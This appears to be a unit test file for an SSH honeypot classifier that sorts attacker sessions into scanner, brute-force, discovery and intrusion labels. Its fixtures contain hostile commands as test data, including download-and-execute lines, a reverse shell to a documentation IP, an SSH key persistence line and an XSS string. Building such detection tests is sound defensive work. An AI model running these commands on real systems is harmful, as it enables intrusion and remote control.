"""Classifier tests. Fixtures here are synthetic *test inputs*; none ship in the product."""

import json
import sys
import tempfile
import unittest
from datetime import datetime, timedelta, timezone
from pathlib import Path

sys.path.insert(0, str(Path(__file__).resolve().parent.parent))

from classifier import classifier as clf  # noqa: E402

T0 = datetime(2026, 1, 15, 12, 0, 0, tzinfo=timezone.utc)


def record(ip="203.0.113.7", offset_s=0, passwords=(), usernames=None, commands=(),
           reason="client_closed", pubkey=0, sid=None, dur=2):
    start = T0 + timedelta(seconds=offset_s)
    usernames = usernames or ["root"] * len(passwords)
    auth = [{"time": start.isoformat(), "username": u, "password": p, "accepted": True}
            for u, p in zip(usernames, passwords)]
    auth += [{"time": start.isoformat(), "username": "root", "password": clf.PUBKEY_SENTINEL, "accepted": False}] * pubkey
    return {
        "session_id": sid or f"{ip}-{offset_s}-{len(auth)}-{len(commands)}",
        "start_time": start.isoformat(),
        "end_time": (start + timedelta(seconds=dur)).isoformat(),
        "src_ip": ip, "src_port": 50000, "dst_port": 2222,
        "client_version": "SSH-2.0-test",
        "auth_attempts": auth,
        "commands": [{"time": start.isoformat(), "input": c} for c in commands],
        "disconnect_reason": reason,
    }


def classify_records(records):
    sessions = [clf.parse_record(r) for r in records]
    assert all(s is not None for s in sessions)
    return clf.classify(sessions)


class LabelTests(unittest.TestCase):
    def test_handshake_only_connection_is_scanner(self):
        (s,) = classify_records([record(reason="handshake_failed")])
        self.assertEqual(s.label, clf.SCANNER)
        self.assertEqual(s.stage, "recon")

    def test_many_credentialless_connections_are_not_brute_force(self):
        """Regression: scanner connects (no password presented) must never count as brute force."""
        recs = [record(offset_s=i, reason="no_channel") for i in range(30)]
        recs += [record(offset_s=40 + i, pubkey=2, reason="no_channel") for i in range(10)]
        labels = {s.label for s in classify_records(recs)}
        self.assertEqual(labels, {clf.SCANNER})

    def test_cross_session_brute_force_by_source_ip(self):
        recs = [record(offset_s=i * 20, passwords=[f"pw{i}"]) for i in range(6)]
        sessions = classify_records(recs)
        self.assertTrue(all(s.label == clf.BRUTE_FORCE for s in sessions))
        self.assertTrue(all(s.stage == "access_attempt" for s in sessions))
        self.assertEqual(sessions[0].ip_window_attempts, 6)

    def test_credentialless_connects_stay_scanner_even_beside_a_guessing_run(self):
        """Regression (found by e2e): correlation must not promote sessions that guessed nothing."""
        recs = [record(offset_s=i * 10, passwords=[f"pw{i}"]) for i in range(6)]
        recs += [record(offset_s=5 + i, reason="no_channel") for i in range(3)]
        recs += [record(offset_s=30, pubkey=2, reason="no_channel")]
        by_kind = {}
        for s in classify_records(recs):
            by_kind.setdefault(s.password_attempts > 0, set()).add(s.label)
        self.assertEqual(by_kind[True], {clf.BRUTE_FORCE})
        self.assertEqual(by_kind[False], {clf.SCANNER})

    def test_below_threshold_is_not_brute_force(self):
        recs = [record(offset_s=i * 20, passwords=[f"pw{i}"]) for i in range(clf.BRUTE_FORCE_MIN_ATTEMPTS - 1)]
        self.assertTrue(all(s.label == clf.SCANNER for s in classify_records(recs)))

    def test_attempts_outside_window_do_not_correlate(self):
        gap = int(clf.BRUTE_FORCE_WINDOW.total_seconds()) + 60
        recs = [record(offset_s=i * gap, passwords=["x"]) for i in range(8)]
        self.assertTrue(all(s.label == clf.SCANNER for s in classify_records(recs)))

    def test_different_ips_do_not_correlate(self):
        recs = [record(ip=f"198.51.100.{i}", offset_s=i, passwords=["x"]) for i in range(1, 9)]
        self.assertTrue(all(s.label == clf.SCANNER for s in classify_records(recs)))

    def test_single_session_with_many_attempts_is_brute_force(self):
        (s,) = classify_records([record(passwords=["a", "b", "c", "d", "e", "f"])])
        self.assertEqual(s.label, clf.BRUTE_FORCE)

    def test_enumeration_is_discovery(self):
        (s,) = classify_records([record(passwords=["x"], commands=["whoami", "uname -a", "ls -la"])])
        self.assertEqual(s.label, clf.DISCOVERY)
        self.assertEqual(s.stage, "post_access")

    def test_reading_etc_passwd_is_discovery_not_intrusion(self):
        (s,) = classify_records([record(passwords=["x"], commands=["cat /etc/passwd"])])
        self.assertEqual(s.label, clf.DISCOVERY)

    def test_payload_download_is_intrusion(self):
        (s,) = classify_records([record(passwords=["x"], commands=["wget http://203.0.113.9/x.sh", "chmod +x x.sh", "./x.sh"])])
        self.assertEqual(s.label, clf.INTRUSION)
        self.assertIn("payload download attempt", s.reasons)

    def test_exec_chain_is_judged_per_fragment(self):
        (s,) = classify_records([record(passwords=["x"], commands=["uname -a; curl http://203.0.113.9/a | sh"])])
        self.assertEqual(s.label, clf.INTRUSION)

    def test_padding_cannot_hide_a_payload(self):
        cmd = "echo " + "A" * 400 + "; wget http://203.0.113.9/p"
        (s,) = classify_records([record(passwords=["x"], commands=[cmd])])
        self.assertEqual(s.label, clf.INTRUSION)

    def test_persistence_and_escalation_are_intrusion(self):
        for cmd in ("echo key >> ~/.ssh/authorized_keys", "crontab -l", "sudo -l", "useradd bob",
                    "bash -i >& /dev/tcp/203.0.113.9/4444 0>&1"):
            with self.subTest(cmd=cmd):
                (s,) = classify_records([record(passwords=["x"], commands=[cmd])])
                self.assertEqual(s.label, clf.INTRUSION)

    def test_unknown_commands_default_to_discovery(self):
        (s,) = classify_records([record(passwords=["x"], commands=["frobnicate --now"])])
        self.assertEqual(s.label, clf.DISCOVERY)

    def test_brute_force_then_commands_keeps_higher_severity_and_notes_it(self):
        recs = [record(offset_s=i * 10, passwords=[f"p{i}"]) for i in range(6)]
        recs.append(record(offset_s=70, passwords=["p6"], commands=["wget http://203.0.113.9/x"]))
        sessions = classify_records(recs)
        self.assertEqual(sessions[-1].label, clf.INTRUSION)
        self.assertTrue(any("password attempts" in r for r in sessions[-1].reasons))


class ParsingTests(unittest.TestCase):
    def test_garbage_records_are_rejected(self):
        for raw in (None, [], "x", {}, {"start_time": "nope", "src_ip": "1.2.3.4"},
                    {"start_time": T0.isoformat(), "src_ip": "not-an-ip"}):
            with self.subTest(raw=raw):
                self.assertIsNone(clf.parse_record(raw))

    def test_control_and_bidi_characters_are_neutralised(self):
        evil = "root\x1b[2J\x07‮evil"
        s = clf.parse_record(record(passwords=["p"], usernames=[evil]))
        self.assertNotIn("\x1b", s.usernames[0])
        self.assertNotIn("\x07", s.usernames[0])
        self.assertNotIn("‮", s.usernames[0])

    def test_html_is_not_altered_only_bounded(self):
        payload = '<img src=x onerror=alert(1)>'
        s = clf.parse_record(record(passwords=["p"], usernames=[payload]))
        self.assertEqual(s.usernames[0], payload)  # escaping is the renderer's job (textContent)

    def test_output_fields_are_length_capped(self):
        s = clf.parse_record(record(passwords=["p" * 5000], commands=["x" * 5000]))
        d = s.to_dict()
        self.assertLessEqual(len(d["password"]), clf.MAX_OUT_FIELD)
        self.assertLessEqual(len(d["commands"][0]), clf.MAX_OUT_FIELD)

    def test_memory_is_bounded_but_counts_are_exact(self):
        s = clf.parse_record(record(passwords=["p"] * 80, commands=["ls"] * 300))
        self.assertEqual(s.password_attempts, 80)
        self.assertEqual(s.command_total, 300)
        self.assertLessEqual(len(s.usernames), clf.MAX_KEPT_CREDENTIALS)
        self.assertLessEqual(len(s.commands), clf.MAX_KEPT_COMMANDS)

    def test_naive_timestamps_are_treated_as_utc(self):
        r = record(passwords=["p"])
        r["start_time"] = "2026-01-15T12:00:00"
        self.assertEqual(clf.parse_record(r).start_time.tzinfo, timezone.utc)


class LoadTests(unittest.TestCase):
    def _write(self, d, name, lines):
        (Path(d) / name).write_text("\n".join(lines) + "\n", encoding="utf-8")

    def test_bad_lines_are_skipped_and_counted_not_fatal(self):
        with tempfile.TemporaryDirectory() as d:
            good = json.dumps(record(passwords=["x"]))
            self._write(d, "ssh_honeypot_2026-01-15.jsonl",
                        [good, "{not json", "[]", json.dumps({"start_time": "bad"}), "", good])
            sessions, skipped = clf.load_sessions(d)
            self.assertEqual(len(sessions), 1)       # duplicate session_id collapsed
            self.assertEqual(skipped, 3)

    def test_missing_directory_yields_empty(self):
        sessions, skipped = clf.load_sessions("/nonexistent/venom/logs")
        self.assertEqual((sessions, skipped), ([], 0))

    def test_non_log_files_are_ignored(self):
        with tempfile.TemporaryDirectory() as d:
            self._write(d, "heartbeat.json", ['{"pid": 1}'])
            self._write(d, "notes.jsonl", [json.dumps(record(passwords=["x"]))])
            sessions, _ = clf.load_sessions(d)
            self.assertEqual(sessions, [])

    def test_context_before_window_still_correlates(self):
        with tempfile.TemporaryDirectory() as d:
            recs = [record(offset_s=i * 30, passwords=[f"p{i}"]) for i in range(6)]
            self._write(d, "ssh_honeypot_2026-01-15.jsonl", [json.dumps(r) for r in recs])
            since = T0 + timedelta(seconds=150)  # window starts mid-run
            sessions, _ = clf.load_sessions(d, since=since)
            self.assertEqual([s.label for s in sessions], [clf.BRUTE_FORCE] * len(sessions))


class SummaryTests(unittest.TestCase):
    def test_empty_summary_is_all_zero(self):
        s = clf.summarize([], T0)
        self.assertEqual((s["sessions"], s["unique_ips"], s["threat_score"]), (0, 0, 0))
        self.assertIsNone(s["previous_threat_score"])
        self.assertEqual([b["percent"] for b in s["breakdown"]], [0.0] * 4)

    def test_counts_and_percentages(self):
        recs = [record(ip="198.51.100.1", offset_s=0, reason="no_channel"),
                record(ip="198.51.100.2", offset_s=1, reason="no_channel"),
                record(ip="198.51.100.3", offset_s=2, passwords=["x"], commands=["wget http://203.0.113.9/x"]),
                record(ip="198.51.100.4", offset_s=3, passwords=["x"], commands=["whoami"])]
        sessions = classify_records(recs)
        s = clf.summarize(sessions, T0 + timedelta(minutes=1))
        self.assertEqual((s["sessions"], s["unique_ips"], s["credentials_captured"]), (4, 4, 2))
        by = {b["label"]: b for b in s["breakdown"]}
        self.assertEqual(by["scanner"]["percent"], 50.0)
        self.assertEqual(by["intrusion"]["count"], 1)
        self.assertAlmostEqual(sum(b["percent"] for b in s["breakdown"]), 100.0)

    def test_threat_score_is_bounded_and_monotonic(self):
        light = classify_records([record(reason="no_channel")])
        heavy = classify_records([record(offset_s=i, ip=f"198.51.100.{i % 250 + 1}", passwords=["x"],
                                         commands=["wget http://203.0.113.9/x"]) for i in range(200)])
        self.assertEqual(clf.threat_score([]), 0)
        self.assertLess(clf.threat_score(light), clf.threat_score(heavy))
        self.assertLessEqual(clf.threat_score(heavy), 100)

    def test_trend_uses_previous_window(self):
        old = classify_records([record(offset_s=-3600 * 30, ip="198.51.100.9", reason="no_channel")])
        new = classify_records([record(offset_s=0, ip="198.51.100.10", passwords=["x"],
                                       commands=["wget http://203.0.113.9/x"])])
        s = clf.summarize(old + new, T0 + timedelta(minutes=1))
        self.assertEqual(s["sessions"], 1)
        self.assertEqual(s["previous_sessions"], 1)
        self.assertGreater(s["threat_score"], s["previous_threat_score"])

    def test_top_sources_ranked_by_severity_then_volume(self):
        recs = [record(ip="198.51.100.1", offset_s=i, reason="no_channel") for i in range(5)]
        recs.append(record(ip="198.51.100.2", offset_s=9, passwords=["x"], commands=["wget http://203.0.113.9/x"]))
        s = clf.summarize(classify_records(recs), T0 + timedelta(minutes=1))
        self.assertEqual(s["top_sources"][0]["src_ip"], "198.51.100.2")


if __name__ == "__main__":
    unittest.main()
